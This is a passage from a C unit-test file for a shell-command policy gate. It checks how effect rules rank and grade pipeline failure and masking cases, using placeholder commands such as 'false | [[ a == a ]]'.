  check(gate, "true <fixture | [[ -e candidate ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "true | [[ a == a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_pipe_masking_grade_winner(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rules[] = {
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 3102),
      pipeline_masking_proof_rule(commands, SG_VERDICT_DENY, 3103, false),
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_MATCH, SG_VERDICT_DENY, 3103);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 3103);
  check(gate, "false | [[ -e probe ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        3102);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 3102);
  rules[0].outcome = SG_VERDICT_DENY_ESCALATE;
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY_ESCALATE, 3102);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_masking_grade_unproved_scope(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *worker = command_policy("worker");
  sg_effect_rule_t rules[] = {
      pipeline_masking_proof_rule(worker, SG_VERDICT_DENY, 3104, false),
      pipeline_masking_proof_rule(worker, SG_VERDICT_DENY, 3105, true),
      pipeline_setup_failure_rule(worker, SG_VERDICT_REVIEW, 3106),
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 2) == SG_OK);
  check(gate, "worker <fixture | peer", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "worker | peer", SG_EFFECT_NO_MATCH, 0, 0);
  CHECK(sg_gate_set_effect_rules(gate, rules, 3) == SG_OK);
  check(gate, "worker <fixture | peer", SG_EFFECT_UNKNOWN, SG_VERDICT_REVIEW,
        3106);
  check(gate, "worker | peer <fixture", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_pipe_masking_grade_distinct_phase_keys(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rules[] = {
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 3107),
      pipeline_setup_failure_rule(commands, SG_VERDICT_DENY, 3108),
      pipeline_masking_proof_rule(commands, SG_VERDICT_DENY, 3109, false),
      pipeline_masking_proof_rule(commands, SG_VERDICT_DENY, 3110, true),
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 4) == SG_OK);
  check(gate, "true <fixture | [[ a == a ]]", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        3110);
  check(gate, "true <fixture | [[ -e probe ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 3108);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_MATCH, SG_VERDICT_DENY, 3109);
  check(gate, "false | [[ -e probe ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        3107);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_masking_grade_repeated_selectors(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *peer = command_policy("peer");
  st_policy_t *worker = command_policy("worker");
  enum { RULES = 40 };
  sg_effect_rule_t rules[RULES];
  for (size_t j = 0; j < RULES; ++j)
    rules[j] = pipeline_masking_proof_rule(j < RULES - 2 ? peer : worker,
                                           SG_VERDICT_DENY, 3200 + j, j % 2u);
  CHECK(sg_gate_set_effect_rules(gate, rules, RULES) == SG_OK);
  check(gate, "worker <fixture | [[ a == a ]]", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 3200 + RULES - 2);
  check(gate, "worker <fixture | [[ -e probe ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "peer <fixture | [[ a == a ]]", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        3200);
  sg_gate_free(gate);
  st_policy_free(peer);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_pipe_masking_grade_ignores_nonmatching_argv(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *subject = command_policy("command -- worker");
  sg_effect_rule_t rule =
      pipeline_masking_proof_rule(subject, SG_VERDICT_DENY, 3111, true);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "worker <fixture | [[ a == a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "command -- worker <fixture | [[ a == a ]]", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 3111);
  check(gate, "[[ a == a ]] | command -- worker <fixture", SG_EFFECT_NO_MATCH,
        0, 0);
  sg_gate_free(gate);
  st_policy_free(subject);
  st_policy_free(commands);
}

static void test_pipe_masking_proof_installation(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rule =
      pipeline_masking_proof_rule(commands, SG_VERDICT_DENY, 3112, false);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  for (unsigned phase = 0; phase <= 1; ++phase) {
    sg_effect_rule_t bad =
        pipeline_masking_proof_rule(commands, SG_VERDICT_DENY, 3113, phase);
    bad.first.owner_policy = NULL;
    CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
    bad = pipeline_masking_proof_rule(commands, SG_VERDICT_DENY, 3113, phase);
    bad.second = bad.first;
    CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
    bad.second = (sg_effect_clause_t){0};
    bad.join = SG_EFFECT_JOIN_OWNER;
    CHECK(sg_gate_set_effect_rules(gate, &bad, 1) == SG_ERR_INVALID);
  }
  check(gate, "false | [[ a == a ]]", SG_EFFECT_MATCH, SG_VERDICT_DENY, 3112);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_run_duplicate_id_validation(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t saved =
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 4110);
  CHECK(sg_gate_set_effect_rules(gate, &saved, 1) == SG_OK);
  sg_effect_rule_t repeated[] = {
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 4111),
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 4111),
  };
  CHECK(sg_gate_set_effect_rules(gate, repeated, 2) == SG_ERR_INVALID);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4110);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_run_id_order(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rules[24];
  for (size_t j = 0; j < sizeof rules / sizeof rules[0]; ++j)
    rules[j] = pipeline_failure_rule(commands, SG_VERDICT_DENY, 4200 + 23u - j);
  CHECK(sg_gate_set_effect_rules(gate, rules, 24) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4200);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4200);
  check(gate, "false | [[ a != a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_run_proved_id_order(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rules[32];
  for (size_t j = 0; j < sizeof rules / sizeof rules[0]; ++j)
    rules[j] = pipeline_masking_proof_rule(commands, SG_VERDICT_DENY,
                                           4300 + 31u - j, false);
  CHECK(sg_gate_set_effect_rules(gate, rules, 32) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4300);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4300);
  check(gate, "false | [[ -e probe ]]", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_run_trailing_different_scope(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *miss = command_policy("worker");
  st_policy_t *hit = command_policy("false");
  enum { N = 72 };
  sg_effect_rule_t rules[N];
  for (size_t j = 0; j < N; ++j)
    rules[j] = pipeline_failure_rule(j < N - 1 ? miss : hit, SG_VERDICT_DENY,
                                     4400 + j);
  CHECK(sg_gate_set_effect_rules(gate, rules, N) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4400 + N - 1);
  check(gate, "false | [[ a != a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(miss);
  st_policy_free(hit);
  st_policy_free(commands);
}

static void test_pipe_run_rank_boundary(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rules[] = {
      pipeline_failure_rule(commands, SG_VERDICT_REVIEW, 4500),
      pipeline_failure_rule(commands, SG_VERDICT_REVIEW, 4501),
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 4507),
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 4506),
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 4) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4506);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4506);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_run_phase_boundary(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rules[20];
  for (size_t j = 0; j < 20; ++j)
    rules[j] =
        j < 10
            ? pipeline_failure_rule(commands, SG_VERDICT_DENY, 4600 + j)
            : pipeline_setup_failure_rule(commands, SG_VERDICT_DENY, 4600 + j);
  CHECK(sg_gate_set_effect_rules(gate, rules, 20) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4600);
  check(gate, "true <fixture | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4610);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_run_grade_boundary(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t rules[30];
  for (size_t j = 0; j < 30; ++j)
    rules[j] = j < 15
                   ? pipeline_failure_rule(commands, SG_VERDICT_DENY, 4700 + j)
                   : pipeline_masking_proof_rule(commands, SG_VERDICT_DENY,
                                                 4700 + j, false);
  CHECK(sg_gate_set_effect_rules(gate, rules, 30) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_MATCH, SG_VERDICT_DENY, 4715);
  check(gate, "false | [[ -e probe ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4700);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_run_nonpipeline_boundary(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *peer = command_policy("peer");
  sg_effect_rule_t rules[] = {
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 4800),
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 4801),
      {.id = 4802,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_RESTRICT_ON_MATCH,
       .first = {.kind = SG_EFFECT_COMMAND, .owner_policy = peer}},
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 4803),
      pipeline_failure_rule(commands, SG_VERDICT_DENY, 4804),
  };
  CHECK(sg_gate_set_effect_rules(gate, rules, 5) == SG_OK);
  check(gate, "false | [[ a == a ]]; peer", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        4802);
  check(gate, "false | [[ a == a ]]; proceed", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4800);
  sg_gate_free(gate);
  st_policy_free(peer);
  st_policy_free(commands);
}

static void test_pipe_run_unmodeled_phases(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *worker = command_policy("worker");
  sg_effect_rule_t rules[24];
  for (size_t j = 0; j < 24; ++j)
    rules[j] =
        j < 12 ? pipeline_masking_proof_rule(worker, SG_VERDICT_DENY, 4900 + j,
                                             true)
               : pipeline_setup_failure_rule(worker, SG_VERDICT_DENY, 4900 + j);
  CHECK(sg_gate_set_effect_rules(gate, rules, 24) == SG_OK);
  check(gate, "worker <fixture | peer", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4912);
  check(gate, "worker | peer <fixture", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(worker);
  st_policy_free(commands);
}

static void test_pipe_run_two_alternating_scopes(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *scope[] = {command_policy("worker"), command_policy("peer")};
  sg_effect_rule_t rules[36];
  for (size_t j = 0; j < 36; ++j)
    rules[j] = pipeline_failure_rule(scope[j % 2u], SG_VERDICT_DENY, 5000 + j);
  CHECK(sg_gate_set_effect_rules(gate, rules, 36) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "false | [[ a == a ]]; peer | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 5001);
  check(gate, "worker | [[ a == a ]]; peer | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 5000);
  sg_gate_free(gate);
  st_policy_free(scope[0]);
  st_policy_free(scope[1]);
  st_policy_free(commands);
}

static void test_pipe_run_three_selector_eviction(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  st_policy_t *scope[] = {command_policy("worker"), command_policy("peer"),
                          command_policy("false")};
  sg_effect_rule_t rules[51];
  for (size_t j = 0; j < 51; ++j)
    rules[j] = pipeline_failure_rule(scope[j % 3u], SG_VERDICT_DENY, 5100 + j);
  CHECK(sg_gate_set_effect_rules(gate, rules, 51) == SG_OK);
  check(gate, "false | [[ a == a ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 5102);
  check(gate, "peer | [[ a == a ]]", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 5101);
  check(gate, "true | [[ a == a ]]", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  for (unsigned j = 0; j < 3; ++j)
    st_policy_free(scope[j]);
  st_policy_free(commands);
}

static void test_pipe_run_capacity(void) {
  st_policy_t *commands;
  sg_gate_t *gate = pipeline_failure_gate(&commands);
  sg_effect_rule_t *rules = malloc(SG_EFFECT_MAX_RULES * sizeof *rules);
  CHECK(rules);
  for (size_t j = 0; j < SG_EFFECT_MAX_RULES; ++j)
    rules[j] = pipeline_setup_failure_rule(commands, SG_VERDICT_DENY,
                                           6000 + SG_EFFECT_MAX_RULES - j);
  CHECK(sg_gate_set_effect_rules(gate, rules, SG_EFFECT_MAX_RULES) == SG_OK);
  free(rules);
  check(gate, "true <fixture | [[ a == a ]]", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 6001);
  check(gate, "[[ a == a ]] | true <fixture", SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(commands);
}

static void test_pipe_run_differential(void) {
  st_policy_t *limit;
  sg_gate_t *gate = pipeline_failure_gate(&limit);
  st_policy_t *matching[2] = {command_policy("false"), command_policy("false")};
  st_policy_t *missing[2] = {command_policy("peer"), command_policy("peer")};
  enum { N = 40 };
  sg_effect_rule_t joined[N], split[N];
  static const char *const source[] = {
      "false | [[ a == a ]]",
      "false <fixture | [[ -e probe ]]",
      "! [[ a == a ]] | false <fixture",
      "false <fixture | peer",
      "false <fixture | [[ a != a ]] || proceed",
      "peer | [[ a == a ]]",
  };
  static shell_dep_graph_t retained;
  for (unsigned v = 0; v < 16; ++v) {
    for (unsigned j = 0; j < N; ++j) {
      st_policy_t **group = ((j / 5u + v) % 3u) ? matching : missing;
      bool setup = (j / 5u & 1u) != 0;
      bool proof = (j / 10u & 1u) != 0;
      sg_verdict_t severity =
          (v & 1u) && j >= N / 2u ? SG_VERDICT_DENY : SG_VERDICT_REVIEW;
      sg_effect_rule_t rule =
          proof ? pipeline_masking_proof_rule(group[0], severity, 15000 + N - j,
                                              setup)
          : setup
              ? pipeline_setup_failure_rule(group[0], severity, 15000 + N - j)
              : pipeline_failure_rule(group[0], severity, 15000 + N - j);
      joined[j] = split[j] = rule;
      split[j].first.owner_policy = group[j % 2u];
    }
    for (size_t i = 0; i < sizeof source / sizeof source[0]; ++i) {
      CHECK(shell_dep_graph_parse(source[i], strlen(source[i]), "/project",
                                  NULL, &retained) == SHELL_DEP_OK);
      sg_effect_result_t a, b;
      CHECK(sg_gate_set_effect_rules(gate, joined, N) == SG_OK);
      CHECK(sg_gate_evaluate_effects(gate, &retained, SHELL_DEP_OK, &a) ==
            SG_OK);
      CHECK(sg_gate_set_effect_rules(gate, split, N) == SG_OK);
      CHECK(sg_gate_evaluate_effects(gate, &retained, SHELL_DEP_OK, &b) ==
            SG_OK);
      CHECK(a.status == b.status);
      if (a.status != SG_EFFECT_NO_MATCH)
        CHECK(a.verdict == b.verdict && a.rule_id == b.rule_id &&
              a.first_owner == b.first_owner &&
              a.second_owner == b.second_owner);
    }
  }
  sg_gate_free(gate);
  st_policy_free(limit);
  for (unsigned j = 0; j < 2; ++j) {
    st_policy_free(matching[j]);
    st_policy_free(missing[j]);
  }
}

int main(void) {
  test_pipe_run_differential();
  test_pipe_run_capacity();
  test_pipe_run_three_selector_eviction();
  test_pipe_run_two_alternating_scopes();
  test_pipe_run_unmodeled_phases();
  test_pipe_run_nonpipeline_boundary();
  test_pipe_run_grade_boundary();
  test_pipe_run_phase_boundary();
  test_pipe_run_rank_boundary();
  test_pipe_run_trailing_different_scope();
  test_pipe_run_proved_id_order();
  test_pipe_run_id_order();
  test_pipe_run_duplicate_id_validation();
  test_pipe_masking_proof_installation();
  test_pipe_masking_grade_ignores_nonmatching_argv();
  test_pipe_masking_grade_repeated_selectors();
  test_pipe_masking_grade_distinct_phase_keys();
  test_pipe_masking_grade_unproved_scope();
  test_pipe_masking_grade_winner();
  test_pipe_proved_setup_masking();
  test_pipe_proved_raw_masking();
  test_pipe_setup_failure_opaque_wrapper();
  test_pipe_setup_failure_installation();
  test_pipe_setup_failure_reuses_ranked_projection();
  test_pipe_setup_failure_keeps_byteflow_distinct();
  test_pipe_setup_failure_unsupported_direct();
  test_pipe_setup_failure_scope_separation();
  test_pipe_setup_failure_preservation();
  test_pipe_failure_not_byteflow();
  test_pipe_failure_wrapped_member();
  test_pipe_failure_repeated_scope();
  test_pipe_failure_policy_identity();
  test_pipe_failure_installation_shape();
  test_pipe_failure_setup_not_return();
  test_pipe_failure_unknown_model();
  test_pipe_failure_list_and_reachability();
  test_pipe_failure_opaque_returns();
  test_pipe_failure_different_tail_status();
  test_pipe_failure_either_result_builtin();
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  test_effect_argument_view();
  test_occurrence_local_effect_arguments();
  test_declared_expanded_operand();
  test_expanded_file_tree();
  test_invocation_cwd_file_tree();
  test_invocation_cwd_tail_tree();
  test_declared_data_argument();
  test_declared_data_tail();
  test_expanded_data_argument();
  test_disjoint_background_output_operands();
  test_disjoint_background_output_sets();
  test_disjoint_captured_background_outputs();
  test_protected_argv_parameter();
  test_protected_diagnostic_origin();
  test_declared_argument_origin_tail();
  test_lowered_scalar_copy_origin();
  test_default_origin_history_demand();
  test_retained_slice_tail_view();
  test_dynamic_for_list_origin();
  test_approved_executable_request();
  test_cwd_tree_request();
  test_explicit_relative_executable_request();
  test_exact_executable_request();
  test_cwd_within_launch_environment_workspace();
  test_launch_files_under_effective_workspace();
  test_declared_file_tail_under_effective_workspace();
  test_inherited_environment_value_alternatives();
  test_launch_path_environment_tree();
  test_declared_traversal_roots();
  test_declared_workspace_output_set();
  test_declared_verification_setting_fallback();
  test_declared_helper_argv_tail();
  test_declared_helper_output_scope();
  test_declared_lock_update_key();
  test_declared_setting_environment_fallback();
  test_declared_last_verification_setting();
  test_declared_last_verification_marker();
  test_declared_last_verification_pair();
  test_declared_last_setting_set();
  test_declared_marker_absence();
  test_declared_deadline_operand();
  test_declared_source_fields();
  test_declared_guarded_glob_targets();
  test_declared_code_literal_origin();
  test_expanded_code_literal_origin();
  test_static_effect_argument_shape();
  test_explicit_launch_stdin();
  test_declared_stdin_classes();
  test_declared_pipe_producer();
  test_paths_and_atomic_install(gate);
  test_pipe(gate);
  test_join(gate);
  test_operand_roles(gate);
  test_five_policies(gate);
  test_policy_defined_utility();
  test_context_opcodes();
  test_aux_fd_handoff();
  test_explicit_destination();
  test_cleanup_attempt();
  test_cleanup_many_singletons();
  test_single_file_budget();
  test_two_file_budget();
  test_two_target_order_promotion();
  test_file_retry_routes();
  test_command_retry_class();
  test_retry_schedule_promotion();
  test_keyed_command_retry();
  test_many_route_selectors();
  test_protected_declared_operand();
  test_same_command_operand_pair();
  test_staged_manifest_publication();
  test_declared_job_workspace();
  test_pipe_descriptor_routes();
  test_pipe_stream_index();
  test_stdout_only_pipe();
  test_inherited_stdin();
  test_fresh_file_policy();
  test_keyed_fresh_file();
  test_requested_staging_path();
  test_requested_file_tree();
  test_required_explicit_environment();
  test_effective_environment_precedence();
  test_effective_environment_precedence_set();
  test_launch_environment_absence();
  test_effective_launch_environment();
  test_proved_launch_environment_presence();
  test_proved_environment_literal_mismatch();
  test_pipe_environment_literal();
  test_pipe_environment_precedence();
  test_child_environment_prefix();
  test_prior_command_key();
  test_shared_key_route();
  test_declared_key_cleanup();
  test_cleanup_after_single_reverse_query();
  test_declared_fresh_key();
  test_declared_key_budget();
  test_declared_attempt_limit();
  test_configurable_attempt_limit();
  test_keyed_verification_reset();
  test_prior_success();
  test_umask_policy();
  test_proved_launch_umask();
  test_inherited_cpu_soft_limit();
  test_inherited_descriptor_soft_limit();
  test_inherited_process_soft_limit();
  test_inherited_fsize_soft_limit();
  test_distinct_size_limit_seeds();
  test_inherited_core_soft_limit();
  test_inherited_data_soft_limit();
  test_inherited_stack_soft_limit();
  test_inherited_as_soft_limit();
  test_setup_umask_policy();
  test_proved_setup_umask();
  test_retained_file_tree_effects();
  test_scoped_output_open();
  test_scoped_input_open();
  test_input_open_prior_success();
  test_keyed_input_open_prior_success();
  test_original_open_modes_select_route_budget();
  test_input_open_route_budgets();
  test_declared_path_tail_route_budgets();
  test_combined_pathname_open_budget();
  test_fresh_input_open();
  test_final_file_binding_requires_prior_verification();
  test_cleanup_of_selected_launch_binding();
  test_input_open_cleanup();
  test_interleaved_open_directions();
  test_workspace_input_across_alternative_opens();
  test_stdin_launch_file_in_tree();
  test_stdin_file_matches_declared_operand();
  test_truncation_of_effective_stdin();
  test_output_setup_file_size_bound();
  test_invocation_cwd_in_declared_workspace();
  test_mixed_option_setting_precedence();
  test_auxiliary_descriptor_scope_and_mode();
  test_auxiliary_file_tree_handoff();
  test_launch_stdin_output_files_distinct();
  test_launch_output_requires_append_binding();
  test_common_lexical_output_across_alternative_opens();
  test_output_file_matches_declared_operand();
  test_launch_output_file_in_tree();
  test_builtin_report_launch_output();
  test_output_open_prior_success();
  test_scoped_open_verification();
  test_scoped_open_invalidation();
  test_exact_open_verification();
  test_declared_input_truncation();
  test_declared_diagnostic_separation();
  test_output_open_cleanup();
  test_mixed_file_attempt_budget();
  test_scoped_open_cleanup();
  test_captured_file_freshness();
  test_output_open_attempt_limit();
  test_scoped_output_attempt_limit();
  test_distinct_output_path_budget();
  test_fixed_builtin_prior_success();
  test_external_pipeline_prior_success();
  test_prior_success_pair_reuse();
  test_prior_success_status_table(gate);
  test_prior_success_if_list_table(gate);
  test_prior_success_elif_table(gate);
  test_prior_success_nested_if(gate);
  test_prior_success_brace(gate);
  test_compound_setup_effects(gate);
  test_scope_join(gate);
  test_reduction(gate);
  test_repeated_verifier(gate);
  test_many_rules(gate);
  test_effect_outside_argv_stop(gate);
  test_work_limit(gate);
  test_output_tie();
  test_deciding_policy();
  CHECK(sg_gate_set_effect_rules(gate, NULL, 0) == SG_OK);
  sg_effect_result_t empty;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &empty) == SG_OK);
  CHECK(empty.status == SG_EFFECT_NO_MATCH);
  sg_gate_free(gate);
  return 0;
}
